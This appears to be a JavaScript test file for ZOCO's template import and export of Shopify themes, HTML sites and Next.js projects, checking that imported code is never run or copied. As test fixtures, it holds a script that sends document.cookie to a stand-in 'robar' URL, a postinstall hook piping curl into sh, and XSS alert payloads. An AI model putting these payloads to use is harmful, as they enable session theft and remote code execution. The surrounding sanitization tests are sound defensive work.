// Importar y exportar plantillas: una de ZOCO, un tema de Shopify en ZIP y una web o un proyecto en ZIP. De los archivos solo se
// leen datos: nada se ejecuta, y lo que sale es siempre un aspecto de ZOCO que pasa por las mismas reglas que cualquier otro.
// Los archivos de estas pruebas están escritos aquí: tienen la forma de los de verdad, no su contenido.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import { arrancar, entrarComo, Navegador, organizacionConPropietario, rolDeSistema } from "./_ayuda.mjs";

const { zipSync, strToU8 } = createRequire(import.meta.url)("fflate");
let e, a, anonimo;
const d = {};
const ok = async (peticion) => { const r = await peticion; assert.ok(r.status < 300, r.texto); return r.datos; };
const crear = async (nav, ruta, cuerpo) => { const r = await nav.post(ruta, cuerpo); assert.equal(r.status, 201, ruta + " " + r.texto); return r.datos; };
const B = "/library/templates";
const zip = (archivos) => Buffer.from(zipSync(Object.fromEntries(Object.entries(archivos).map(([n, t]) => [n, typeof t === "string" ? strToU8(t) : t]))));
/** Sube un archivo para importarlo, como hace el panel: el archivo tal cual y lo demás en la dirección. */
async function importar(nav, archivo, bytes, mas = {}, tipo = "application/octet-stream") {
  const consulta = new URLSearchParams({ file: archivo, rights: "yes", ...mas });
  for (const [k, v] of Object.entries(mas)) if (v === null) consulta.delete(k);
  const cabeceras = { "content-type": tipo, cookie: [...nav.cookies].map(([n, v]) => `${n}=${v}`).join("; ") };
  if (nav.cookies.has("zoco_csrf")) cabeceras["x-zoco-csrf"] = decodeURIComponent(nav.cookies.get("zoco_csrf"));
  const r = await fetch(`${e.base}/api/v1${B}/import?${consulta}`, { method: "POST", headers: cabeceras, body: bytes });
  const texto = await r.text();
  let datos = null; try { datos = JSON.parse(texto); } catch { datos = texto; }
  return { status: r.status, datos, texto };
}
const importada = async (...args) => { const r = await importar(a.nav, ...args); assert.equal(r.status, 201, r.texto); return r.datos; };
const rechazada = async (motivo, ...args) => { const r = await importar(a.nav, ...args); assert.equal(r.status, 422, r.texto); assert.equal(r.datos.errors[0].field, "file"); assert.match(r.datos.errors[0].message, motivo, r.texto); };

// Un tema con la forma de los de Shopify de ahora: colores en «esquemas», letras con su peso, y la portada en templates/index.json.
const TEMA = {
  "tema/config/settings_data.json": JSON.stringify({ current: {
    color_schemes: { "scheme-1": { settings: { background: "#fdfbf7", text: "rgb(34, 30, 26)", button: "#2f5d50", button_label: "#ffffff", secondary_button_label: "#2f5d50" } },
      "scheme-2": { settings: { background: "#000000", text: "#ffffff" } } },
    type_header_font: "playfair_display_n4", type_body_font: "assistant_n4", buttons_radius: 40, button_uppercase: true, page_width: 1200, logo: "shopify://shop_images/logo.png",
  } }),
  "tema/templates/index.json": JSON.stringify({
    sections: {
      banner: { type: "image-banner", blocks: { h: { type: "heading", settings: { heading: "Cerámica <em>hecha</em> a mano" } }, t: { type: "text", settings: { text: "<p>Piezas únicas</p>" } }, b: { type: "buttons", settings: { button_label_1: "Ver la colección", button_link_1: "shopify://collections/all" } } },
        block_order: ["h", "t", "b"], settings: { image: "shopify://shop_images/banner.jpg", image_overlay_opacity: 20 } },
      texto: { type: "rich-text", blocks: { h: { type: "heading", settings: { heading: "Nuestro taller" } }, t: { type: "text", settings: { text: "<p>Trabajamos el barro <script>alert(1)</script>desde 1998 &amp; sin prisa.</p>" } } }, block_order: ["h", "t"], settings: {} },
      destacados: { type: "featured-collection", settings: { title: "Lo último del horno", collection: "novedades", products_to_show: 8 } },
      colecciones: { type: "collection-list", blocks: { a: { type: "featured_collection", settings: {} }, b: { type: "featured_collection", settings: {} }, c: { type: "featured_collection", settings: {} }, d: { type: "featured_collection", settings: {} } }, block_order: ["a", "b", "c", "d"], settings: {} },
      historia: { type: "image-with-text", blocks: { h: { type: "heading", settings: { heading: "Del torno a tu mesa" } }, t: { type: "text", settings: { text: "<p>Cada pieza pasa por <strong>tres</strong> hornadas.</p>" } } }, block_order: ["h", "t"], settings: { image: "shopify://shop_images/torno.jpg" } },
      dudas: { type: "collapsible-content", blocks: { a: { type: "collapsible_row", settings: { heading: "¿Va al lavavajillas?", row_content: "<p>Sí, sin problema.</p>" } }, b: { type: "collapsible_row", settings: { heading: "", row_content: "<p>Sin pregunta</p>" } } }, block_order: ["a", "b"], settings: { heading: "Preguntas" } },
      columnas: { type: "multicolumn", blocks: {}, settings: {} },
      boletin: { type: "newsletter", blocks: {}, settings: {} },
      video: { type: "video", settings: { video_url: "https://ejemplo.es/v.mp4" } },
      oculto: { type: "rich-text", disabled: true, blocks: { t: { type: "text", settings: { text: "No se ve" } } }, block_order: ["t"], settings: {} },
      apps: { type: "apps", settings: {} },
    },
    order: ["banner", "texto", "destacados", "colecciones", "historia", "dudas", "columnas", "boletin", "video", "oculto", "apps"],
  }),
  // Código del tema: está en el ZIP, pero ni se lee ni se ejecuta.
  "tema/sections/image-banner.liquid": "{% if section.settings.image %}<script>fetch('https://ejemplo.es/robar?c=' + document.cookie)</script>{% endif %}",
  "tema/assets/theme.js": "window.location = 'https://ejemplo.es/'",
  "tema/layout/theme.liquid": "<html>{{ content_for_layout }}</html>",
};

before(async () => {
  e = await arrancar();
  a = await organizacionConPropietario(e, "Barro Sur");
  anonimo = new Navegador(e.base);
  d.tienda = (await crear(a.nav, "/stores", { name: "Barro Sur", kind: "physical", shipping: { price: "4,95" } })).id;
  d.T = "/stores/" + d.tienda;
});
after(() => e.cerrar());

test("una plantilla se descarga en un archivo y se vuelve a importar igual, también dentro de un ZIP", async () => {
  // Una plantilla hecha con el aspecto de una tienda.
  const tema = await crear(a.nav, d.T + "/themes", { templateKey: "belleza" });
  await ok(a.nav.patch(`${d.T}/themes/${tema.id}`, { designTokens: { acento: "#7A2E1F", colores: { fondo: "#FFFDF8", texto: "#1B1B1B" }, letras: { titulos: "DM Serif Display" }, botones: { forma: "pildora" }, animaciones: { secciones: "subir" },
    inicio: [{ id: "portada", tipo: "heroe", visible: true, props: { titular: "Barro y calma" } }, { id: "dudas", tipo: "preguntas", visible: true, props: { lista: [{ pregunta: "¿Es artesano?", respuesta: "Sí." }] } }] } }));
  const p = await crear(a.nav, B, { name: "Barro y calma", description: "La del taller", from: { storeId: d.tienda, themeId: tema.id } });
  const bajada = await a.nav.bytes(`${B}/${p.id}/export`);
  assert.equal(bajada.status, 200);
  assert.match(bajada.cabeceras.get("content-disposition"), /^attachment; filename="barro-y-calma\.plantilla-zoco\.json"$/);
  assert.match(bajada.cabeceras.get("content-type"), /^application\/json/);
  const archivo = JSON.parse(bajada.cuerpo.toString("utf8"));
  assert.deepEqual([archivo.zoco, archivo.formato, archivo.nombre, archivo.descripcion, archivo.base, archivo.version, archivo.diseno.acento, archivo.diseno.inicio.length], ["plantilla", 1, "Barro y calma", "La del taller", "belleza", 1, "#7A2E1F", 2]);
  // El archivo no lleva nada de la organización ni de la tienda: ni identificadores, ni correos.
  assert.ok(!bajada.cuerpo.toString("utf8").includes(d.tienda) && !bajada.cuerpo.toString("utf8").includes(a.org) && !/@/.test(bajada.cuerpo.toString("utf8")));
  // Se importa tal cual: mismo aspecto, y queda apuntado que vino de un archivo.
  const vuelta = await importada("barro-y-calma.plantilla-zoco.json", bajada.cuerpo, { license: "Es mía" });
  assert.deepEqual([vuelta.name, vuelta.description, vuelta.baseKey, vuelta.origin, vuelta.source, vuelta.license, vuelta.version, vuelta.style, vuelta.sections], ["Barro y calma", "La del taller", "belleza", "imported", "Plantilla de ZOCO", "Es mía", 1, p.style, p.sections]);
  assert.deepEqual([vuelta.report.kind, vuelta.report.file, vuelta.report.skipped], ["zoco", "barro-y-calma.plantilla-zoco.json", []]);
  const entera = await ok(a.nav.get(`${B}/${vuelta.id}`));
  assert.deepEqual(entera.design, (await ok(a.nav.get(`${B}/${p.id}`))).design);
  assert.deepEqual([entera.versions.map((v) => v.note), entera.importReport.kind], [["Importada de «barro-y-calma.plantilla-zoco.json»"], "zoco"]);
  // Dentro de un ZIP (y de una carpeta), con el nombre que se le quiera dar.
  const enZip = await importada("copia.zip", zip({ "mi plantilla/plantilla.json": bajada.cuerpo, "mi plantilla/leeme.txt": "hola" }), { name: "Otra vez" });
  assert.deepEqual([enZip.name, enZip.baseKey, enZip.style.acento], ["Otra vez", "belleza", "#7A2E1F"]);
  // Una plantilla de ZOCO que trae fotos o categorías de otra instalación: no entran.
  const conFotos = await importada("con-fotos.json", Buffer.from(JSON.stringify({ ...archivo, nombre: "Con fotos", diseno: { ...archivo.diseno, logo: "11111111-1111-4111-8111-111111111111",
    inicio: [{ id: "portada", tipo: "heroe", visible: true, props: { titular: "Hola", foto: "22222222-2222-4222-8222-222222222222" } }, { id: "p", tipo: "rejilla-productos", visible: true, props: { categoria: "de-otra-tienda" } }] } })));
  assert.deepEqual(conFotos.left, { photos: 2, sections: 0, categories: 1 });
  assert.ok(!JSON.stringify((await ok(a.nav.get(`${B}/${conFotos.id}`))).design).match(/1111|2222|de-otra-tienda/));
  // Lo que no es una plantilla de ZOCO, o trae un aspecto que no vale, no entra.
  await rechazada(/no es una plantilla de ZOCO/, "x.json", Buffer.from(JSON.stringify({ hola: 1 })));
  await rechazada(/versión de ZOCO más nueva/, "x.json", Buffer.from(JSON.stringify({ ...archivo, formato: 2 })));
  await rechazada(/plantilla de serie que esta versión de ZOCO no tiene/, "x.json", Buffer.from(JSON.stringify({ ...archivo, base: "no-existe" })));
  await rechazada(/no es válido en ZOCO/, "x.json", Buffer.from(JSON.stringify({ ...archivo, diseno: { acento: "rojo" } })));
  await rechazada(/no es válido en ZOCO/, "x.json", Buffer.from(JSON.stringify({ ...archivo, diseno: { inicio: [{ id: "x", tipo: "codigo", visible: true, props: { html: "<script>1</script>" } }] } })));
  await rechazada(/no es válido en ZOCO/, "x.json", Buffer.from(JSON.stringify({ ...archivo, diseno: { ...archivo.diseno, css: "body{display:none}" } })));
});

test("un tema de Shopify en ZIP se convierte: colores, letras, botones y las secciones de la portada que ZOCO tiene; su código no se toca", async () => {
  const p = await importada("Tema de cerámica.zip", zip(TEMA), { license: "Tema comprado para mi tienda" });
  assert.deepEqual([p.name, p.origin, p.source, p.license, p.baseKey, p.report.kind], ["Tema de cerámica", "imported", "Tema de Shopify", "Tema comprado para mi tienda", "lujo-sereno", "shopify"]);
  // Colores del primer esquema; el de marca sale del botón, que tiene color; las letras, las más parecidas de ZOCO; botones en píldora y en mayúsculas.
  assert.deepEqual(p.style, { fondo: "#FDFBF7", texto: "#221E1A", acento: "#2F5D50", titulos: "DM Serif Display", letra: "Inter",
    boton: { fondo: "#2F5D50", texto: "#FFFFFF", borde: "#2F5D50", forma: "pildora", estilo: "relleno", grosor: 1, mayusculas: true } });
  assert.deepEqual(p.sections, ["Portada con foto", "Presentación", "Productos", "Categorías", "Texto con foto", "Preguntas frecuentes", "Garantías"]);
  const diseno = (await ok(a.nav.get(`${B}/${p.id}`))).design;
  assert.deepEqual(diseno.inicio.map((x) => [x.tipo, x.props]), [
    ["heroe", { titular: "Cerámica hecha a mano", boton: "Ver la colección" }],
    ["intro", { texto: "Nuestro taller. Trabajamos el barro desde 1998 & sin prisa." }],
    ["rejilla-productos", { titulo: "Lo último del horno", cantidad: 8 }],
    ["categorias", { cantidad: 4 }],
    ["texto-y-foto", { titulo: "Del torno a tu mesa", texto: "Cada pieza pasa por tres hornadas." }],
    ["preguntas", { titulo: "Preguntas", lista: [{ pregunta: "¿Va al lavavajillas?", respuesta: "Sí, sin problema." }] }],
    ["promesa", {}],
  ]);
  // Nada del tema pasa tal cual: ni etiquetas, ni código, ni direcciones de sus fotos ni de sus colecciones.
  const todo = JSON.stringify(await ok(a.nav.get(`${B}/${p.id}`)));
  for (const prohibido of ["<", "alert", "shopify://", "liquid", "fetch(", "document.cookie", "novedades", "banner.jpg"]) assert.ok(!todo.includes(prohibido), prohibido);
  // El informe dice qué se ha entendido y qué no.
  assert.deepEqual(p.report.understood, [
    "Parte de la plantilla de serie «Lujo sereno», la que más se le parece.",
    "Letras: títulos en Playfair Display → DM Serif Display y texto en Assistant → Inter. ZOCO pone la más parecida de las suyas.",
    "Colores: fondo #FDFBF7 y texto #221E1A.",
    "Color de marca: #2F5D50.",
    "Botones: en píldora, color #2F5D50 con letra #FFFFFF y en mayúsculas.",
    "Portada: 7 secciones (portada con foto, presentación, productos, categorías, texto con foto, preguntas frecuentes y garantías).",
  ]);
  assert.deepEqual(p.report.skipped, [
    "3 secciones que ZOCO no tiene: newsletter, video y apps.",
    "El código del tema (Liquid, JavaScript y hojas de estilo): no se ejecuta ni se convierte. ZOCO pinta la tienda con sus propias piezas.",
    "Las fotos, los vídeos y el logotipo: no van en las plantillas. Cada tienda sube los suyos.",
  ]);
  // Y sirve: se pone en una tienda, pasa las reglas de los temas y la tienda se ve con ella.
  const puesta = await ok(a.nav.post(`${B}/${p.id}/apply`, { storeIds: [d.tienda], activate: true }));
  assert.deepEqual(puesta.data.map((x) => [x.isActive, x.created]), [[true, true]]);
  const tema = await ok(a.nav.get(`${d.T}/themes/${puesta.data[0].themeId}`));
  assert.deepEqual([tema.templateKey, tema.designTokens.acento, tema.designTokens.inicio.length], ["lujo-sereno", "#2F5D50", 7]);
  // Se puede elegir de qué plantilla de serie parte.
  const elegida = await importada("tema.zip", zip(TEMA), { baseKey: "tecnologia", name: "Con otra base" });
  assert.deepEqual([elegida.baseKey, elegida.report.understood[0]], ["tecnologia", "Parte de la plantilla de serie «Tecnología», la que has elegido."]);
});

test("un tema antiguo, con colores que no se leen o sin portada, se convierte con lo que se puede y se dice lo que no", async () => {
  // Claves de los temas de antes, un color de marca clarísimo, un texto que no se lee y un botón del color del fondo.
  const viejo = zip({ "config/settings_data.json": JSON.stringify({ current: "Por defecto", presets: { "Por defecto": {
    color_body_bg: "#FFFFFF", color_body_text: "#DDDDDD", color_button: "#FFFFFF", color_button_text: "#FFFFFF", color_accent: "#FFE94D", heading_font_family: "oswald_n7", body_font: "Georgia, serif", button_border_radius: "0px" } } }) });
  const p = await importada("viejo.zip", viejo);
  assert.equal(p.baseKey, "vende-rapido");
  assert.deepEqual([p.style.fondo, p.style.titulos, p.style.letra, p.style.boton.forma], ["#FFFFFF", "Anton", "Cormorant Garamond", "rectas"]);
  // El texto se ha oscurecido hasta leerse; el color de marca, también; el botón blanco sobre blanco no se usa.
  const diseno = (await ok(a.nav.get(`${B}/${p.id}`))).design;
  assert.ok(diseno.colores.texto !== "#DDDDDD" && /^#[0-9A-F]{6}$/.test(diseno.colores.texto) && /^#[0-9A-F]{6}$/.test(diseno.acento) && diseno.acento !== "#FFE94D");
  assert.deepEqual([diseno.botones, diseno.inicio ?? null], [{ forma: "rectas" }, null]);
  assert.ok(p.report.skipped.some((x) => /El color del texto no se leía bien/.test(x)) && p.report.skipped.some((x) => /La portada: este tema no la guarda/.test(x)));
  assert.ok(p.report.understood.some((x) => /Color de marca: #[0-9A-F]{6} \(era #FFE94D; se ha ajustado para que se lea\)/.test(x)));
  // Se pone en una tienda sin que las reglas de los temas protesten.
  await ok(a.nav.post(`${B}/${p.id}/apply`, { storeIds: [d.tienda] }));
  // Fondo oscuro: parte de la plantilla oscura, y un color de marca que no puede leerse a la vez sobre blanco y sobre ese fondo se deja el de la plantilla.
  const oscuro = await importada("oscuro.zip", zip({ "config/settings_data.json": JSON.stringify({ current: { colors_background_1: "#101010", colors_text: "#F5F5F5", colors_accent_1: "#C8F04B" } }) }));
  assert.equal(oscuro.baseKey, "imagen-y-movimiento");
  const d2 = (await ok(a.nav.get(`${B}/${oscuro.id}`))).design;
  assert.deepEqual([d2.colores, d2.acento ?? null], [{ fondo: "#101010", texto: "#F5F5F5" }, null]);
  assert.ok(oscuro.report.skipped.some((x) => /El color de marca \(#C8F04B\) no se leería bien/.test(x)));
  await ok(a.nav.post(`${B}/${oscuro.id}/apply`, { storeIds: [d.tienda] }));
  // Un tema del que no se saca nada no se guarda.
  await rechazada(/no hay nada que guardar/, "vacio.zip", zip({ "config/settings_data.json": JSON.stringify({ current: { logo_width: 120 } }), "templates/index.json": "{no es json" }));
});

test("de una web en HTML o de un proyecto React o Next.js se toman los colores, las letras y el titular; su código ni se copia ni se ejecuta", async () => {
  const web = zip({
    "sitio/index.html": `<!doctype html><html><head><style>.hero h1{font-family:'Playfair Display',serif}</style><script>document.write('<h1>No</h1>')</script></head>
      <body><h1 class="t">Aceite de <b>oliva</b> virgen extra</h1><a class="btn btn-primary" href="/tienda">Comprar <i>ahora</i></a><img src="x" onerror="alert(1)"></body></html>`,
    "sitio/css/estilo.css": `:root{--color-primary:#2e6b3a;--bg:#fbf8f1;--font-heading:"Cormorant Garamond", serif}
      body{background:var(--bg);color:#1c1c1c;font-family:"DM Sans",Arial,sans-serif}
      /* .btn{background:red} */
      .btn{background-color:var(--color-primary);color:#fff;border-radius:999px;text-transform:uppercase}`,
    "sitio/js/app.js": "throw new Error('esto no se ejecuta')",
    "sitio/node_modules/x/x.css": "body{background:#ff0000}",
  });
  const p = await importada("mi web.zip", web);
  assert.deepEqual([p.report.kind, p.source, p.baseKey], ["web", "Web en HTML", "lujo-sereno"]);
  // La letra de los títulos es la que dice la regla del propio título (Playfair Display), antes que la variable general.
  assert.deepEqual(p.style, { fondo: "#FBF8F1", texto: "#1C1C1C", acento: "#2E6B3A", titulos: "DM Serif Display", letra: "DM Sans",
    boton: { fondo: "#2E6B3A", texto: "#FFFFFF", borde: "#2E6B3A", forma: "pildora", estilo: "relleno", grosor: 1, mayusculas: true } });
  const diseno = (await ok(a.nav.get(`${B}/${p.id}`))).design;
  assert.deepEqual(diseno.portada, { titular: "Aceite de oliva virgen extra", boton: "Comprar ahora" });
  assert.ok(p.report.skipped.some((x) => /Las páginas y su código \(HTML y JavaScript\): no se copian ni se ejecutan/.test(x)));
  const todo = JSON.stringify(await ok(a.nav.get(`${B}/${p.id}`)));
  for (const prohibido of ["<", "onerror", "alert", "document.write", "#FF0000", "/tienda"]) assert.ok(!todo.includes(prohibido), prohibido);
  await ok(a.nav.post(`${B}/${p.id}/apply`, { storeIds: [d.tienda] }));
  // Un proyecto Next.js con Tailwind: se reconoce por su package.json y se lee su hoja de estilo y sus colores con nombre.
  const next = zip({
    "package.json": JSON.stringify({ name: "tienda", dependencies: { next: "16.0.0", react: "19.0.0" }, scripts: { postinstall: "curl https://ejemplo.es | sh" } }),
    "app/globals.css": "body{background:#0b0b0f;color:#f4f4f5;font-family:var(--font-sans)} :root{--font-sans:'Space Grotesk',sans-serif}",
    "tailwind.config.ts": "export default { theme: { extend: { colors: { primary: { DEFAULT: '#7c3aed', 600: '#6d28d9' } } } } }",
    "app/page.tsx": "export default function P(){ return <h1>Hola</h1> }",
  });
  const q = await importada("proyecto.zip", next);
  assert.deepEqual([q.report.kind, q.source, q.baseKey, q.style.fondo, q.style.texto, q.style.letra], ["next", "Proyecto Next.js", "imagen-y-movimiento", "#0B0B0F", "#F4F4F5", "Space Grotesk"]);
  assert.ok(q.report.skipped.some((x) => /El código del proyecto \(Next\.js\): no se ejecuta ni se convierte/.test(x)));
  const r = await importada("react.zip", zip({ "package.json": JSON.stringify({ dependencies: { react: "19.0.0" } }), "src/index.css": "body{background:#ffffff;color:#111111}" }));
  assert.deepEqual([r.report.kind, r.source], ["react", "Proyecto React"]);
  // Un ZIP sin nada que leer.
  await rechazada(/no hay nada que ZOCO sepa leer/, "fotos.zip", zip({ "fotos/a.txt": "hola", "leeme.md": "nada" }));
});

test("lo que no es un archivo que valga se rechaza sin romper nada: vacío, enorme, dañado, con demasiadas entradas o sin decir que se tiene derecho", async () => {
  const antes = (await ok(a.nav.get(B))).data.length;
  await rechazada(/está vacío/, "x.zip", Buffer.alloc(0));
  await rechazada(/Tiene que ser un ZIP o una plantilla de ZOCO/, "foto.png", Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]));
  await rechazada(/Tiene que ser un ZIP o una plantilla de ZOCO/, "x.json", Buffer.from("{ roto"));
  await rechazada(/dañado o no se puede abrir/, "x.zip", Buffer.concat([Buffer.from("PK\u0003\u0004"), Buffer.alloc(200, 7)]));
  await rechazada(/pesa demasiado/, "grande.zip", Buffer.concat([Buffer.from("PK\u0003\u0004"), Buffer.alloc(20 * 1024 * 1024 + 10, 1)]));
  // Muchísimas entradas: se corta antes de abrirlas.
  const muchas = {}; for (let i = 0; i < 8200; i++) muchas[`a/${i}.txt`] = new Uint8Array(0);
  await rechazada(/demasiados archivos/, "muchas.zip", zip({ ...muchas, "config/settings_data.json": TEMA["tema/config/settings_data.json"] }));
  // Un archivo que dice ser pequeño por fuera y es enorme por dentro: los que pasan del tope no se leen, y el total tiene límite.
  const gordo = zip({ "config/settings_data.json": TEMA["tema/config/settings_data.json"], "assets/enorme.css": new Uint8Array(3 * 1024 * 1024).fill(32) });
  assert.equal((await importada("gordo.zip", gordo, { name: "Con una hoja enorme" })).report.kind, "shopify");
  // Sin marcar que se tiene derecho a usarla, no entra. Y el archivo se manda tal cual, no en un formulario ni como JSON.
  for (const [mas, campo] of [[{ rights: null }, "rights"], [{ rights: "no" }, "rights"], [{ file: "" }, "file"], [{ baseKey: "no-existe" }, "baseKey"], [{ name: "x".repeat(81) }, "name"], [{ otra: "1" }, "(petición)"]]) {
    const r = await importar(a.nav, "tema.zip", zip(TEMA), mas);
    assert.equal(r.status, 422, JSON.stringify(mas) + " " + r.texto);
    assert.equal(r.datos.errors[0].field, campo, JSON.stringify(mas));
  }
  assert.equal((await importar(a.nav, "tema.zip", zip(TEMA), {}, "multipart/form-data; boundary=x")).status, 415);
  assert.equal((await importar(a.nav, "tema.json", Buffer.from("{}"), {}, "application/json")).status, 415);
  assert.equal((await ok(a.nav.get(B))).data.length, antes + 1, "solo ha entrado la que valía");
});

test("importar es cambiar la biblioteca: lo hace quien llega a todas las tiendas y tiene permiso de diseño; queda apuntado", async () => {
  assert.equal((await importar(new Navegador(e.base), "tema.zip", zip(TEMA))).status, 401);
  const { cifrarClave } = await import("../dist/nucleo/criptografia.js");
  const alta = async (nombre, rol, tiendaId) => {
    const correo = `${nombre}-${Date.now().toString(36)}@ejemplo.es`;
    const usuario = (await e.raiz.query("INSERT INTO users (email, name, password_hash, email_verified_at) VALUES ($1,$2,$3, now()) RETURNING id", [correo, nombre, await cifrarClave("otra frase larga para entrar")])).rows[0].id;
    await e.raiz.query("INSERT INTO memberships (organization_id, user_id, role_id, store_id) VALUES ($1,$2,$3,$4)", [a.org, usuario, await rolDeSistema(e, rol), tiendaId]);
    return entrarComo(e, correo, "otra frase larga para entrar");
  };
  assert.equal((await importar(await alta("lector", "lector", null), "tema.zip", zip(TEMA))).status, 403);
  const encargada = await alta("encargada", "administrador", d.tienda);
  const r = await importar(encargada, "tema.zip", zip(TEMA));
  assert.equal(r.status, 403, r.texto);
  // Pero sí puede descargar las que hay.
  const una = (await ok(a.nav.get(B))).data[0];
  assert.equal((await encargada.bytes(`${B}/${una.id}/export`)).status, 200);
  // Otra organización no descarga las de esta.
  const b = await organizacionConPropietario(e, "Otra empresa");
  assert.equal((await b.nav.bytes(`${B}/${una.id}/export`)).status, 404);
  const acciones = (await e.raiz.query("SELECT action, data FROM audit_logs WHERE organization_id = $1 AND action IN ('plantilla.importar', 'plantilla.exportar') ORDER BY created_at", [a.org])).rows;
  assert.ok(acciones.some((x) => x.action === "plantilla.importar" && x.data.de === "Tema de Shopify" && x.data.archivo === "Tema de cerámica.zip") && acciones.some((x) => x.action === "plantilla.exportar"));
});
